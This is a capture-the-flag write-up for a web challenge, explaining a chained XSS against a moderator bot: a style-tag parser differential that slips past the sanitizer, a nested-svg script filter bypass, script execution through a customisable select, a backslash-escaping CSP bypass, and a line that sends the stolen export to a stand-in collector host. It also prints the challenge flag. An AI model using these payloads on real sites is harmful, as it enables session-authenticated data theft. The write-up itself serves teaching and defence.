# Formforge

**BackdoorCTF 2026 · Web** · exploit: [exploit.mjs](exploit.mjs)

## The service

You submit HTML for a form, the server cleans it, and a moderator bot (WebKit) opens the preview. The flag is on `/moderator/export`, which needs the bot's cookie.

There are four defences:

1. `sanitize-html` keeps a short list of tags and removes all attributes.
2. `preview.js` removes every `svg > script` before showing the form.
3. `preview.js` also removes frames, and keeps watching for new ones.
4. The policy `script-src 'self'` blocks inline scripts and scripts from other sites.

Scripts inserted with `innerHTML` do not normally run either. My first attempts used `<iframe srcdoc>`. The frame was removed every time before it could load.

## Step 1: past the sanitizer

`<style>` is on the allowed list, and its content is treated as plain text. The sanitizer and the browser disagree about where it ends:

```html
<style></style/> ...payload... </style>
```

The sanitizer does not accept `</style/>` as a closing tag, so it sees the payload as text inside the style and leaves it alone. The browser does accept it, and the payload becomes real elements.

## Step 2: past the script filter

The filter looks for `svg > script`, which means a **direct** child. One extra element is enough:

```html
<svg><g><script href="..."></script></g></svg>
```

## Step 3: making the script run

This is the main trick. In a customisable `<select>`, the browser copies the chosen `<option>` into `<selectedcontent>`:

```html
<select>
  <selectedcontent></selectedcontent>
  <option> <svg><g><script href="..."></script></g></svg> </option>
</select>
```

The script inside the option does not run, but in the bot's WebKit version the **copy** does. The technique comes from PortSwigger's article [Achieving the impossible: XSS in innerHTML without equals](https://portswigger.net/research/achieving-the-impossible-xss-in-innerhtml-without-equals).

## Step 4: a script the policy allows

The script must come from the site itself. One file there repeats a URL parameter inside a string:

```js
const page = String(req.query.page || '').replace(/"/g, '\\"');
// response:  var __page="${page}";
```

Quotes are escaped, but backslashes are not. Sending `\"` produces `\\"`: an escaped backslash, followed by a quote that closes the string. Whatever comes next is code, served from an allowed address.

## Step 5: getting the flag out

The code reads `/moderator/export` with the bot's cookie. `connect-src 'self'` stops it from sending the result elsewhere with `fetch`, but the policy does not limit where the page itself may go:

```js
fetch('/moderator/export').then(r => r.text())
  .then(t => location = 'https://COLLECTOR/?flag=' + encodeURIComponent(t))
```

## Flag

`flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`

## The lesson

- Two parsers that disagree about one tag undo the whole filter. Clean HTML with the same parser that will display it.
- When escaping quotes, escape backslashes first, or use `JSON.stringify`. Another script on the same site did exactly that.
- A filter for `svg > script` misses `svg script`. One character decides whether nested elements count.
